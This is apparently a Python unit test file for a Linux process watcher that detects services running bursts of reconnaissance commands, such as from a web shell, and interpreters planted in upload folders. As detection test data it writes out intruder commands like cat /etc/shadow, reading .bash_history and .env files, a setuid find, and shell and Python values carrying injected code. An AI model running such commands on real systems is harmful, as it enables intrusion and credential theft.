        t = self.lab.clock.t
        self.look(self.LOOK + (("/usr/bin/ss", ["ss", "-tulpn"]),), first=500)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[1:4], ["6 inspection commands in 5 seconds (id, whoami, uname, cat /etc/passwd, ps, ...)",
                                                   "started by: dash", "time: " + mod.both_times(t)])
        self.assertEqual(self.w.judge.known.looked["web.service"]["kinds"], ["id", "whoami", "uname", "cat", "ps", "ss"])
        # within the hour after a message nothing more is said, and what was not said is not taken for known
        self.tick(600)
        self.look(self.LOOK + (("/usr/bin/last", ["last"]),), first=600)
        self.ticks(120)
        self.assertEqual(self.lab.notices(), [])
        self.assertNotIn("last", self.w.judge.known.looked["web.service"]["kinds"])
        self.tick(3600)
        self.look(self.LOOK + (("/usr/bin/last", ["last"]),), first=700)
        self.assertEqual(len(self.lab.notices()), 1)
        # another program that starts them (the same commands through python3 this time): said
        self.tick(3700)
        self.lab.proc(800, cgroup=WEB, exe="/usr/bin/python3.12", argv=["python3", "/srv/app/x.py"], ppid=100)
        for ev in (("fork", 100, 800), ("open", 800, "/usr/bin/python3.12"), ("open", 800, LD), ("exec", 800)):
            self.w.feed(ev)
        self.look(self.LOOK, first=810, parent=800)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[2], "started by: python3.12")
        self.assertEqual(self.w.judge.known.looked["web.service"]["by"], ["dash", "python3.12"])
        self.tick(3700)
        self.look(self.LOOK, first=830, parent=800)
        self.look(self.LOOK, first=840)
        self.assertEqual(self.lab.notices(), [])
        # every process of the unit counts: a new kind of command from a helper that holds no socket itself
        # (and whose parent is process 1) is said like the web app's own
        self.tick(3700)
        self.lab.proc(900, cgroup=WEB, exe="/usr/local/bin/monitor", ppid=1)
        self.look((("/usr/bin/lsblk", ["lsblk"]),), first=901, parent=900)
        self.look(self.LOOK, first=910)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[1:3], ["5 inspection commands in 4 seconds (lsblk, id, whoami, uname, cat /etc/passwd)",
                                                   "started by: monitor, dash"])
        self.assertIn("lsblk", self.w.judge.known.looked["web.service"]["kinds"])
        self.assertEqual(self.w.judge.known.looked["web.service"]["by"], ["dash", "python3.12", "monitor"])
        self.assertEqual((mod.LOOK_AGAIN, mod.LOOK_KINDS, mod.LOOK_STARTERS), (3600, 60, 20))
        # what known.json says about it is never trusted
        self.w.stop()
        known = self.known()
        self.assertEqual(sorted(known["looked"]["web.service"]), ["by", "kinds", "t"])
        for odd in (7, "x", [1], {"web.service": 5}, {"web.service": {"t": "x", "kinds": "id", "by": [1, None, "a\x1bb" * 30] * 30}},
                    {"web.service": {"kinds": ["k%d" % n for n in range(500)]}}):
            known["looked"] = odd
            with open(self.lab.state + "/known.json", "w") as fh:
                json.dump(known, fh)
            self.w = self.watcher()
            had = self.w.judge.known.looked.get("web.service", {"t": 0, "kinds": [], "by": []})
            self.assertEqual(sorted(had), ["by", "kinds", "t"])
            self.assertTrue(len(had["kinds"]) <= 60 and len(had["by"]) <= 20 and isinstance(had["t"], int))
            self.assertTrue(all(isinstance(x, str) and len(x) <= 40 and "\x1b" not in x for x in had["kinds"] + had["by"]))

    def test_known_programs_do_not_matter(self):
        """a web app that learned id, uname and the rest long ago must still not run them all in a row"""
        self.look(self.LOOK, gap=400)                      # far apart: learned one by one, no sign
        self.arm()
        self.assertEqual(sorted(self.known()["units"]["web.service"]),
                         ["/usr/bin/cat", "/usr/bin/dash", "/usr/bin/id", "/usr/bin/ps", "/usr/bin/uname", "/usr/bin/whoami"])
        self.look(self.LOOK, first=300)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[0], "The service web.service is looking around:")
        self.ticks(120)
        self.assertEqual(self.lab.notices(), [])           # and nothing "new" about them

    def test_the_threshold(self):
        """not a sign: no "who am I" among them, fewer than 4 kinds, more than a minute, a service that does not answer the network"""
        plain = (("/usr/bin/ps", ["ps"]), ("/usr/bin/df", ["df", "-h"]), ("/usr/bin/free", ["free"]),
                 ("/usr/bin/uptime", ["uptime"]), ("/usr/bin/ss", ["ss"]), ("/usr/bin/id", ["id"]))
        self.look(plain)                                   # one "who am I" only
        self.tick(61)
        self.look((("/usr/bin/id", ["id"]), ("/usr/bin/id", ["id", "-u"]), ("/usr/bin/whoami", ["whoami"]),
                   ("/usr/bin/uname", ["uname"]), ("/usr/bin/id", ["id", "-g"]), ("/usr/bin/whoami", ["whoami"])), first=300)
        self.tick(61)                                      # three kinds only
        self.look(self.LOOK, first=400, gap=16)            # five in 64 seconds
        self.tick(61)
        # cat, head and the like count only for the files an intruder reads; find is "who am I" only with -perm
        self.look((("/usr/bin/cat", ["cat", "/var/log/app.log"]), ("/usr/bin/head", ["head", "-n", "1", "/etc/motd"]),
                   ("/usr/bin/find", ["find", "/srv", "-name", "*.js"]), ("/usr/bin/ps", ["ps"]), ("/usr/bin/df", ["df"]),
                   ("/usr/bin/id", ["id"])), first=500)
        self.tick(61)
        self.assertEqual(self.lab.notices(), [])
        # the same commands in a service that does not answer the network: a cron job may look around
        self.lab.proc(600, cgroup="/system.slice/cron.service", exe="/usr/bin/dash", ppid=3)
        self.look(self.LOOK, first=601, parent=600, cgroup="/system.slice/cron.service")
        self.tick(61)
        self.assertEqual(self.lab.notices(), [])
        # and now the real thing, with the files and the find that count
        self.look((("/usr/bin/find", ["find", "/", "-perm", "-4000"]), ("/usr/bin/tail", ["tail", "/root/.bash_history"]),
                   ("/usr/bin/cat", ["cat", "/etc/shadow"]), ("/usr/bin/ss", ["ss", "-tulpn"]),
                   ("/usr/bin/less", ["less", "/home/app/.env"])), first=700)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[1],
                         "5 inspection commands in 4 seconds (find, tail /root/.bash_history, cat /etc/shadow, ss, less /home/app/.env)")

    def test_one_short_shell_for_each_command(self):
        """a web shell starts a new command line for every command: each one is gone when the next comes, and it is still seen"""
        t = self.lab.clock.t
        for n, (prog, argv) in enumerate(self.LOOK):
            sh = 800 + 10 * n
            self.shell(sh, 100, command=" ".join(argv))
            self.ran(sh + 1, sh, prog, argv)
            self.w.feed(("exit", sh + 1))
            self.w.feed(("exit", sh))
            self.lab.gone(sh)
            self.lab.gone(sh + 1)
            self.tick(70 if n == 1 else 3)                 # (the watcher forgets ended processes after a minute)
        got = self.lab.texts()
        self.assertEqual(len(got), 0)                      # 70 s between the second and the third: more than a minute in all
        self.tick(61)
        for n, (prog, argv) in enumerate(self.LOOK):
            sh = 900 + 10 * n
            self.shell(sh, 100, command=" ".join(argv))
            self.ran(sh + 1, sh, prog, argv)
            self.w.feed(("exit", sh + 1))
            self.w.feed(("exit", sh))
            self.lab.gone(sh)
            self.lab.gone(sh + 1)
            self.tick(3)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:3], ["The service web.service is looking around:",
                                                 "5 inspection commands in 12 seconds (id, whoami, uname, cat /etc/passwd, ps)",
                                                 "started by: dash"])
        self.assertGreater(self.lab.clock.t, t)

    def test_every_process_of_the_unit_counts(self):
        """in a unit that answers the network it does not matter which process looks around: a helper without a socket, a child of process 1"""
        self.lab.proc(1000, cgroup=WEB, exe="/usr/local/bin/helper", ppid=1)        # no socket, no server name
        self.look((("/usr/bin/ps", ["ps"]), ("/usr/bin/df", ["df"]), ("/usr/bin/who", ["who"]), ("/usr/bin/uptime", ["uptime"])),
                  first=1001, parent=1000)
        self.assertEqual(self.lab.notices(), [])           # (four commands, one "who am I")
        self.look((("/usr/bin/id", ["id"]),), first=1010, parent=1000)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[:3], ["The service web.service is looking around:",
                                                  "5 inspection commands in 4 seconds (ps, df, who, uptime, id)", "started by: helper"])
        # the helper's commands and the web app's are one look-around: they are the unit's
        self.tick(3700)
        self.look((("/usr/bin/ss", ["ss"]), ("/usr/bin/last", ["last"]), ("/usr/bin/w", ["w"])), first=1020, parent=1000)
        self.look((("/usr/bin/getent", ["getent", "passwd"]), ("/usr/bin/sudo", ["sudo", "-l"])), first=1030)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[1:3], ["5 inspection commands in 4 seconds (ss, last, w, getent, sudo)",
                                                   "started by: helper, dash"])
        # commands whose parent is process 1 (each was handed over to it, or the kernel dropped messages): the same
        self.tick(3700)
        self.look(self.LOOK, first=1040, parent=1)
        got = self.lab.texts()
        self.assertEqual(len(got), 1)
        self.assertEqual(got[0].split("\n")[1:3], ["5 inspection commands in 4 seconds (id, whoami, uname, cat /etc/passwd, ps)",
                                                   "started by: systemd"])

    def test_names_a_program_goes_by(self):
        """which.debianutils is which, w.procps is w, iptables is called through xtables-nft-multi, busybox ps is ps"""
        def kind(prog, argv):
            self.lab.proc(4000, cgroup=WEB, argv=argv, ppid=150)
            return mod.inspection({"prog": prog, "pid": 4000, "argv": None})
        self.assertEqual(kind("/usr/bin/which.debianutils", ["/bin/sh", "/usr/bin/which", "curl"]), ("which", False, "which"))
        self.assertEqual(kind("/usr/bin/w.procps", ["w"]), ("w", True, "w"))
        self.assertEqual(kind("/usr/sbin/xtables-nft-multi", ["iptables", "-L"]), ("iptables", False, "iptables"))
        self.assertEqual(kind("/usr/bin/busybox", ["busybox", "ps"]), ("ps", False, "ps"))
        self.assertEqual(kind("/usr/bin/busybox", ["busybox", "sh"]), None)
        self.assertEqual(kind("/usr/bin/python3.12", ["python3", "x.py"]), None)
        self.assertEqual(kind("/usr/bin/cat", ["cat", "/home/app/.ssh/authorized_keys"]), ("cat", False, "cat /home/app/.ssh/authorized_keys"))
        self.assertEqual(kind("/usr/bin/cat", ["cat", "/etc/sudoers"]), ("cat", True, "cat /etc/sudoers"))
        self.assertEqual(kind("/usr/bin/cat", ["cat"]), None)
        self.assertEqual(kind("/usr/bin/find", ["find", "/", "-perm", "-4000"]), ("find", True, "find"))
        self.assertEqual(kind("/usr/bin/sudo", ["sudo", "-l"]), ("sudo", True, "sudo"))
        # env shows the environment; env that only starts another program shows nothing
        self.assertEqual(kind("/usr/bin/env", ["env"]), ("env", False, "env"))
        self.assertEqual(kind("/usr/bin/env", ["env", "-0"]), ("env", False, "env"))
        self.assertEqual(kind("/usr/bin/env", ["/usr/bin/env", "-i", "PATH=/usr/bin", "run-parts", "--lsbsysinit", "/etc/update-motd.d"]), None)
        self.assertEqual(kind("/usr/bin/env", ["env", "python3", "x.py"]), None)
        self.assertEqual(len(mod.INSPECT), 49)
        self.assertEqual(len(mod.WHO_AM_I), 10)
        self.assertTrue(mod.WHO_AM_I < mod.INSPECT)

    def test_a_service_that_looks_around_names_itself_for_a_stop_button(self):
        """0.9: the alert about a service that looks around carries the same hint (act=stop_unit, unit)"""
        self.look(self.LOOK)
        got = self.lab.notices()
        self.assertEqual([(n["tag"], n.get("act"), n.get("unit")) for n in got], [("exec", "stop_unit", "web.service")])
        self.assertEqual(got[0]["text"].split("\n")[0], "The service web.service is looking around:")


class TestBytes(unittest.TestCase):
    def test_process_messages(self):
        """made-up process connector messages: fork, exec, exit give their tuples; a thread and an unknown kind give none"""
        self.assertEqual(mod.parse_proc(fork_msg(100, 200)), [("fork", 100, 200)])
        self.assertEqual(mod.parse_proc(exec_msg(200)), [("exec", 200)])
        self.assertEqual(mod.parse_proc(exit_msg(200)), [("exit", 200)])
        self.assertEqual(len(fork_msg(100, 200)), 76)                 # the size the kernel sends
        # a new thread, a thread that ends: not a process
        self.assertEqual(mod.parse_proc(fork_msg(100, 200, thread=True)), [])
        self.assertEqual(mod.parse_proc(exec_msg(200, thread=True)), [])
        self.assertEqual(mod.parse_proc(exit_msg(200, thread=True)), [])
        # kinds this watcher does not use: a new user id (4), a new name (0x200), a core dump (0x40000000)
        for what in (4, 0x40, 0x80, 0x100, 0x200, 0x40000000):
            self.assertEqual(mod.parse_proc(nl_msg(what, struct.pack("=ii", 200, 200))), [])
        # the kernel's answer to the subscription: yes (0), no (1 = not allowed)
        self.assertEqual(mod.parse_proc(nl_msg(0, struct.pack("=I", 0))), [("ack", 0)])
        self.assertEqual(mod.parse_proc(nl_msg(0, struct.pack("=I", 1))), [("ack", 1)])
        # several messages in one buffer
        buf = fork_msg(1, 300) + exec_msg(300) + nl_msg(0x200, b"x" * 24) + exit_msg(300)
        self.assertEqual(mod.parse_proc(buf), [("fork", 1, 300), ("exec", 300), ("exit", 300)])

    def test_odd_process_bytes(self):
        """cut, empty and random process bytes never stop the reader"""
        whole = fork_msg(100, 200)
        for cut in range(len(whole)):
            self.assertEqual(mod.parse_proc(whole[:cut]), [])
        self.assertEqual(mod.parse_proc(b""), [])
        self.assertEqual(mod.parse_proc(exec_msg(5) + whole[:30]), [("exec", 5)])
        # a length that points beyond the buffer, a length of zero
        self.assertEqual(mod.parse_proc(struct.pack("=I", 4000) + whole[4:]), [])
        self.assertEqual(mod.parse_proc(struct.pack("=I", 0) + whole[4:]), [])
        # a message that says "fork" but is too short to hold one
        short = struct.pack("=IIQ", 1, 0, 0) + b"\0\0\0\0"
        cn = struct.pack("=IIIIHH", 1, 1, 0, 0, len(short), 0) + short
        self.assertEqual(mod.parse_proc(struct.pack("=IHHII", 16 + len(cn), 3, 0, 0, 0) + cn), [])
        rnd = random.Random(20261129)
        for _ in range(2000):
            data = bytes(rnd.getrandbits(8) for _ in range(rnd.randint(0, 200)))
            for ev in mod.parse_proc(data):
                self.assertIn(ev[0], ("fork", "exec", "exit", "ack"))

    def test_fanotify_records(self):
        """made-up fanotify records: one, two in one buffer, an overflow record; every descriptor is handed over to be closed"""
        closed = []

        def path_of(fd):
            closed.append(fd)
            return {7: "/usr/bin/id", 8: LD, 9: "/usr/bin/uname", 10: ""}[fd]
        one = fan_rec(mod.FAN_OPEN_EXEC, 7, 200)
        self.assertEqual(mod.parse_fan(one), [(0x1000, 7, 200)])
        self.assertEqual(mod.fan_events(one, path_of), [("open", 200, "/usr/bin/id")])
        two = fan_rec(mod.FAN_OPEN_EXEC, 7, 200) + fan_rec(mod.FAN_OPEN_EXEC, 8, 200)
        self.assertEqual(mod.fan_events(two, path_of), [("open", 200, "/usr/bin/id"), ("open", 200, LD)])
        # the queue ran over: the kernel says so in a record without a file
        over = fan_rec(mod.FAN_OPEN_EXEC, 9, 300) + fan_rec(mod.FAN_Q_OVERFLOW, -1, 0)
        self.assertEqual(mod.fan_events(over, path_of), [("open", 300, "/usr/bin/uname"), ("overflow", "fanotify")])
        # what the watcher itself opens is not reported, and a path that cannot be read gives no tuple:
        # both descriptors are closed all the same
        del closed[:]
        mine = fan_rec(mod.FAN_OPEN_EXEC, 7, 4242) + fan_rec(mod.FAN_OPEN_EXEC, 10, 200) + fan_rec(mod.FAN_OPEN_EXEC, 9, 5)
        self.assertEqual(mod.fan_events(mine, path_of, me=4242), [("open", 5, "/usr/bin/uname")])
        self.assertEqual(closed, [7, 10, 9])
        # cut and random bytes
        self.assertEqual(mod.fan_events(one[:23], path_of), [])
        self.assertEqual(mod.fan_events(b"", path_of), [])
        self.assertEqual(mod.fan_events(struct.pack("=IBBHQii", 0, 3, 0, 24, 0x1000, 7, 1), path_of), [])
        rnd = random.Random(20261129)
        for _ in range(500):
            data = bytes(rnd.getrandbits(8) for _ in range(rnd.randint(0, 120)))
            mod.parse_fan(data)

    def test_the_real_descriptor_is_read_and_closed(self):
        """Kernel.take: the path behind a descriptor is read from /proc/self/fd, with the file's device, number, owner and mode; the descriptor is closed"""
        fd = os.open(PROGRAM, os.O_RDONLY)
        st = os.stat(PROGRAM)
        self.assertEqual(mod.Kernel.take(fd), (os.path.realpath(PROGRAM), (st.st_dev, st.st_ino, st.st_uid, st.st_mode)))
        with self.assertRaises(OSError):
            os.fstat(fd)
        self.assertEqual(mod.Kernel.take(fd), ("", None))  # closed already: no path, no identity, no error
        # the tuples: an open carries the identity when there is one
        buf = fan_rec(mod.FAN_OPEN_EXEC, 7, 200) + fan_rec(mod.FAN_OPEN_EXEC, 8, 201) + fan_rec(mod.FAN_OPEN_EXEC, 9, 202)
        self.assertEqual(mod.fan_events(buf, {7: ("/usr/bin/id", (2049, 77, 0, 33261)), 8: ("/usr/bin/w", None), 9: "/usr/bin/ps"}.get),
                         [("open", 200, "/usr/bin/id", (2049, 77, 0, 33261)), ("open", 201, "/usr/bin/w"), ("open", 202, "/usr/bin/ps")])

    def test_mounts(self):
        """the mount table of process 1: device, mount point and type of every line; odd lines are skipped"""
        text = ("25 30 0:23 / /sys rw,nosuid,nodev,noexec,relatime shared:7 - sysfs sysfs rw\n"
                "30 1 8:1 / / rw,relatime shared:1 - ext4 /dev/sda1 rw,discard\n"
                "31 30 0:26 / /dev/shm rw,nosuid,nodev shared:4 - tmpfs tmpfs rw,inode64\n"
                "98 30 8:17 / /mnt/my\\040disk rw,relatime - ext4 /dev/sdb1 rw\n"
                "99 30 0:51 / /mnt/x rw master:1 shared:2 propagate_from:3 - fuse.sshfs host:/ rw\n"
                "broken line\n"
                "1 2 3\n"
                "40 30 0:40 / /odd rw - \n")
        self.assertEqual(mod.parse_mounts(text), [
            ("0:23", "/sys", "sysfs"), ("8:1", "/", "ext4"), ("0:26", "/dev/shm", "tmpfs"),
            ("8:17", "/mnt/my disk", "ext4"), ("0:51", "/mnt/x", "fuse.sshfs")])
        for typ in ("proc", "sysfs", "cgroup2", "devpts", "autofs", "binfmt_misc", "nsfs"):
            self.assertIn(typ, mod.SKIP_FS)
        for typ in ("ext4", "xfs", "tmpfs", "devtmpfs", "squashfs", "overlay", "nfs4", "vfat", "btrfs"):
            self.assertNotIn(typ, mod.SKIP_FS)


class TestTracker(Base):
    def setUp(self):
        super().setUp()
        self.t = mod.Tracker(now=self.lab.clock)
        self.lab.proc(100, cgroup="/system.slice/web.service", exe="/usr/bin/node", argv=["node", "app.js"], ppid=1)

    def feed(self, *events):
        recs = [self.t.feed(ev) for ev in events]
        return [r for r in recs if r is not None]

    def test_open_before_exec(self):
        """a program's open comes before its exec message: the record has its path, its unit and its parent"""
        self.lab.proc(200, cgroup="/system.slice/web.service", exe="/usr/bin/id", argv=["id", "-u"])
        recs = self.feed(("fork", 100, 200), ("open", 200, "/usr/bin/id"), ("open", 200, LD), ("exec", 200))
        self.assertEqual(len(recs), 1)
        rec = recs[0]
        self.assertEqual((rec["pid"], rec["ppid"], rec["cls"], rec["unit"], rec["prog"], rec["memory"]),
                         (200, 100, "service", "web.service", "/usr/bin/id", False))
        self.assertEqual(rec["t"], T0)
        self.assertEqual(rec["exe_now"], "")              # the kernel named the file: /proc was not asked
        self.assertIsNone(rec["argv"])                    # not read before somebody needs it
        self.assertEqual(mod.argv_of(rec), ["id", "-u"])
        self.assertEqual(self.t.pending, {})
        self.assertEqual(self.t.count["from_fanotify"], 1)

    def test_a_script_is_named_by_its_own_path(self):
        """a script: its own path, not the interpreter's; the parent's program is known for "started by" """
        self.feed(("fork", 1, 100), ("open", 100, "/usr/bin/node"), ("open", 100, LD), ("exec", 100))
        self.lab.proc(210, cgroup="/system.slice/web.service", exe="/usr/bin/dash", argv=["/bin/sh", "/opt/app/job.sh"])
        recs = self.feed(("fork", 100, 210), ("open", 210, "/opt/app/job.sh"), ("open", 210, "/usr/bin/dash"),
                         ("open", 210, LD), ("exec", 210))
        self.assertEqual(recs[0]["prog"], "/opt/app/job.sh")
        self.assertEqual(recs[0]["parent_prog"], "node")
        # a script whose interpreter is a script too: the one the system's interpreter runs names the exec
        # (the first file could be what a failed exec left behind); all of them are in files
        self.lab.proc(211, cgroup="/system.slice/web.service", exe="/usr/bin/perl", argv=["/usr/bin/perl", "/opt/b", "/opt/a"])
        recs = self.feed(("fork", 100, 211), ("open", 211, "/opt/a"), ("open", 211, "/opt/b"), ("open", 211, "/usr/bin/perl"),
                         ("open", 211, LD), ("exec", 211))
        self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/opt/b", ["/opt/a", "/opt/b", "/usr/bin/perl"]))
        self.assertEqual(self.t.pending, {})
        # the same opens from a process that is gone before its command line can be read: the script's
        # name is not believed (it could be what a failed exec left behind), the interpreter names it
        recs = self.feed(("fork", 100, 212), ("open", 212, "/opt/app/job.sh"), ("open", 212, "/usr/bin/dash"),
                         ("open", 212, LD), ("exec", 212))
        self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/usr/bin/dash", ["/opt/app/job.sh", "/usr/bin/dash"]))
        self.assertEqual(self.t.count["scripts_unchecked"], 1)

    def test_an_interpreter_of_ones_own(self):
        """a file that is only NAMED like sh, python3 or node, in no system folder, is the program: it cannot hide under a known script's name"""
        # the trick: a failed exec of a known program leaves its open behind; then the process starts its own "sh"
        recs = self.feed(("fork", 100, 850), ("open", 850, "/usr/bin/node"), ("open", 850, "/var/www/uploads/sh"), ("exec", 850))
        self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/var/www/uploads/sh", ["/usr/bin/node", "/var/www/uploads/sh"]))
        for n, own in enumerate(("/var/www/uploads/python3", "/srv/app/node", "/opt/x/bash", "/home/app/bin/perl", "/tmp/sh",
                                 "/var/lib/app/php8.3", "/usr.evil/bin/sh", "/snapx/bin/sh", "/etc/sh")):
            recs = self.feed(("fork", 100, 860 + n), ("open", 860 + n, "/srv/app/known.sh"), ("open", 860 + n, own),
                             ("open", 860 + n, LD), ("exec", 860 + n))
            self.assertEqual(recs[0]["prog"], own)
        # the system's own interpreters, wherever the system keeps them: the script is named
        for n, real in enumerate(("/usr/bin/dash", "/bin/sh", "/sbin/busybox", "/usr/local/bin/python3", "/snap/node/9/bin/node",
                                  "/lib/klibc/bin/sh", "/usr/lib32/x/sh", "/libx32/sh", "/lib64/sh")):
            self.lab.proc(880 + n, cgroup="/system.slice/web.service", exe=real,
                          argv=[real] + (["sh"] if real.endswith("busybox") else []) + ["/srv/app/known.sh"])
            recs = self.feed(("fork", 100, 880 + n), ("open", 880 + n, "/srv/app/known.sh"), ("open", 880 + n, real),
                             ("open", 880 + n, LD), ("exec", 880 + n))
            self.assertEqual(recs[0]["prog"], "/srv/app/known.sh", real)
        self.assertEqual(mod.SYSTEM_DIRS, ("/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/", "/lib32/", "/libx32/", "/snap/"))
        # any number of files that failed execs left behind: the last one is what runs, and none is lost
        decoys = ["/usr/bin/d%d" % n for n in range(9)]
        recs = self.feed(("fork", 100, 899), *[("open", 899, d) for d in decoys], ("open", 899, "/var/www/uploads/x"), ("exec", 899))
        self.assertEqual((recs[0]["prog"], recs[0]["files"]), ("/var/www/uploads/x", decoys + ["/var/www/uploads/x"]))

    def started(self, pid, files, argv=None, cwd=None, alive=True):
        """One start: the files the process opened to run them, and what /proc shows of it at that moment.
        Returns the name the exec got."""
        if alive:
            self.lab.proc(pid, cgroup="/system.slice/web.service", exe=files[-1], argv=argv, ppid=100, cwd=cwd)
        return self.feed(("fork", 100, pid), *[("open", pid, name) for name in files], ("open", pid, LD), ("exec", pid))[0]["prog"]

    def test_a_script_only_when_its_command_line_names_it(self):
        """a file before sh or python3 is a script only when the command line tells that interpreter to run this very file"""
        known, mine, dash, py = "/srv/app/known.sh", "/var/www/up/x.sh", "/usr/bin/dash", "/usr/bin/python3.12"
        tool, wrapper = "/srv/app/tool.py", "/usr/share/landscape/wrapper"
        for name in (known, mine, "/var/www/up/known.sh", tool, wrapper):
            self.lab.write(name, "#!/bin/sh\n# %s\n" % name, 0o755)
        os.makedirs(self.lab.path("/etc/update-motd.d"))
        os.symlink(wrapper, self.lab.path("/etc/update-motd.d/50-sysinfo"))          # an absolute link, as on a server
        os.link(self.lab.path(known), self.lab.path("/srv/app/alias.sh"))
        # (the two links of this kind in the lab's recorded data, as Ubuntu ships them)
        upgrade = "/usr/bin/do-release-upgrade"
        self.lab.write(upgrade, "#!/usr/bin/python3\n", 0o755)
        os.makedirs(self.lab.path("/usr/lib/ubuntu-release-upgrader"))
        os.symlink("../../bin/do-release-upgrade", self.lab.path("/usr/lib/ubuntu-release-upgrader/check-new-release"))
        self.assertEqual(self.started(1999, [upgrade, py], ["/usr/bin/python3", "/usr/lib/ubuntu-release-upgrader/check-new-release", "-q"]),
                         upgrade)
        os.symlink(tool, self.lab.path("/var/www/up/__import__('os').system('id')"))  # a link whose NAME is code
        os.symlink(known, self.lab.path("/var/www/up/-c"))
        # real script starts: the kernel builds [interpreter, (one word from the #! line), the script's path]
        real = (
            (1, [known, dash], ["/bin/sh", known], None, known),
            (2, [known, dash], ["/bin/sh", "-e", known, "arg"], None, known),
            (3, [known, dash], ["/bin/sh", "-", known], None, known),                 # "#!/bin/sh -"
            (4, ["/srv/app/t.pl", "/usr/bin/perl"], ["/usr/bin/perl", "-w", "/srv/app/t.pl"], None, "/srv/app/t.pl"),
            (5, ["/srv/app/t.awk", "/usr/bin/gawk"], ["/usr/bin/gawk", "-f", "/srv/app/t.awk", "data"], None, "/srv/app/t.awk"),
            (6, [tool, "/usr/bin/env"], ["/usr/bin/env", "python3", tool], None, tool),                   # #!/usr/bin/env python3
            (7, [tool, "/usr/bin/env"], ["/usr/bin/env", "-S python3 -u", tool, "x"], None, tool),
            (8, [known, dash], ["/bin/sh", "./app/known.sh"], "/srv", known),            # started through a relative path
            (9, [known, dash], ["/bin/sh", "../../srv/app/known.sh"], "/var/www", known),
            (10, [wrapper, dash], ["/bin/sh", "/etc/update-motd.d/50-sysinfo"], None, wrapper),            # reached through a link
            (11, [wrapper, dash], ["/bin/sh", "50-sysinfo"], "/etc/update-motd.d", wrapper),
            (12, [known, dash], ["/bin/sh", "/srv/app/alias.sh"], None, known),          # another name of the same file
            (13, [known, "/usr/bin/busybox"], ["/bin/busybox", "sh", known], None, known),
            (14, [known, "/usr/bin/busybox"], ["sh", known], None, known),
            (15, [known, "/usr/bin/bash"], ["/bin/bash", "--login", known], None, known),
            (16, ["/srv/app/t.js", "/usr/bin/node"], ["/usr/bin/node", "--harmony", "/srv/app/t.js"], None, "/srv/app/t.js"),
            (17, [tool, py], ["/usr/bin/python3", "-W ignore", tool], None, tool),      # the one word of a #! line, its value in it
            (18, ["/srv/app/t.sed", "/usr/bin/sed"], ["/bin/sed", "-nf", "/srv/app/t.sed", "in.txt"], None, "/srv/app/t.sed"),
            (19, ["/srv/app/t.pl", "/usr/bin/perl"], ["/usr/bin/perl", "-w -T", "/srv/app/t.pl"], None, "/srv/app/t.pl"),
            (20, ["/srv/app/t.rb", "/usr/bin/ruby3.2"], ["/usr/bin/ruby", "--disable-gems", "/srv/app/t.rb"], None, "/srv/app/t.rb"),
            (21, [known, "/usr/bin/tcsh"], ["/bin/csh", "-f", known], None, known),
            (22, [known, "/usr/bin/zsh"], ["/bin/zsh", "-o errexit", known], None, known))
        for n, files, argv, cwd, want in real:
            self.assertEqual(self.started(2000 + n, files, argv, cwd), want, argv)
        # not a script: what an exec that failed left behind, and then the interpreter with something else
        fake = (
            (1, [known, dash], ["sh", mine], None),                                   # sh /var/www/up/x.sh
            (2, [known, dash], ["sh", "-c", "id; whoami"], None),
            (3, [known, dash], ["sh"], None),                                         # it reads its input
            (4, [known, dash], ["sh", "-s", known], None),
            (5, [known, dash], ["sh", "known.sh"], "/var/www/up"),                    # a file of the same name in another folder
            (6, [known, dash], ["sh", "/var/www/up/gone.sh"], None),
            (7, [known, dash], ["sh", "known.sh"], None),                             # (no working folder to count from)
            (8, [tool, py], ["python3", "-W", tool, "/var/www/up/x.sh"], None),       # the known file as a switch's value
            (9, [tool, py], ["python3", "-c", "__import__('os').system('id')"], "/var/www/up"),
            (10, [known, dash], ["sh", "-c", "id"], "/var/www/up"),                   # (a file named -c is there, and is the script)
            (11, [known, dash], None, None),                                          # alive, and shows no command line
            (12, [known, dash], [""], None),
            (13, [known, "/usr/bin/env"], ["env", "sh", mine], None),
            (14, [known, "/usr/bin/pwsh"], ["pwsh", known], None),                    # a program whose switches are not known here
            # a switch that may swallow the known file as its value: then the next word is what runs
            (15, [known, "/usr/bin/zsh"], ["zsh", "--emulate", known, mine], None),
            (16, ["/srv/app/t.js", "/usr/bin/node"], ["node", "--cpu-prof-dir", "/srv/app/t.js", "/var/www/up/x.js"], None),
            (17, [known, "/usr/bin/mksh"], ["mksh", "-T", known, mine], None),
            (18, [known, "/usr/bin/perl"], ["perl", "-S", "known.sh"], "/srv/app"),   # -S: perl looks along PATH for that name
            (19, [known, dash], ["sh", "-e", "-x", known], None))                     # two switches: more than a #! line can give
        for n, files, argv, cwd in fake:
            self.assertEqual(self.started(2100 + n, files, argv, cwd), files[-1], argv)
        self.assertEqual(self.t.count["scripts_unchecked"], 0)
        # gone before anything can be read: the script's name is not believed (a failed exec of a known script,
        # then a shell that ends at once, would go by that script's name), and that is counted
        self.assertEqual(self.started(2201, [known, dash], alive=False), dash)
        self.assertEqual(self.started(2202, [mine, py], alive=False), py)
        self.assertEqual(self.t.count["scripts_unchecked"], 2)
        # nothing to ask when there is one file, or when the last file is no interpreter of the system
        self.assertEqual(self.started(2301, [dash], ["sh", "-c", "id"]), dash)
        self.assertEqual(self.started(2302, [known, "/var/www/up/sh"], ["sh", known]), "/var/www/up/sh")
        self.assertEqual(self.started(2303, [dash], alive=False), dash)
        self.assertEqual(self.t.count["scripts_unchecked"], 2)
        # the command line that was read for it is kept: nobody has to read it a second time
        self.lab.proc(2400, cgroup="/system.slice/web.service", exe=dash, argv=["/bin/sh", known], ppid=100)
        rec = self.feed(("fork", 100, 2400), ("open", 2400, known), ("open", 2400, dash), ("exec", 2400))[0]
        self.assertEqual((rec["prog"], rec["argv"]), (known, ["/bin/sh", known]))
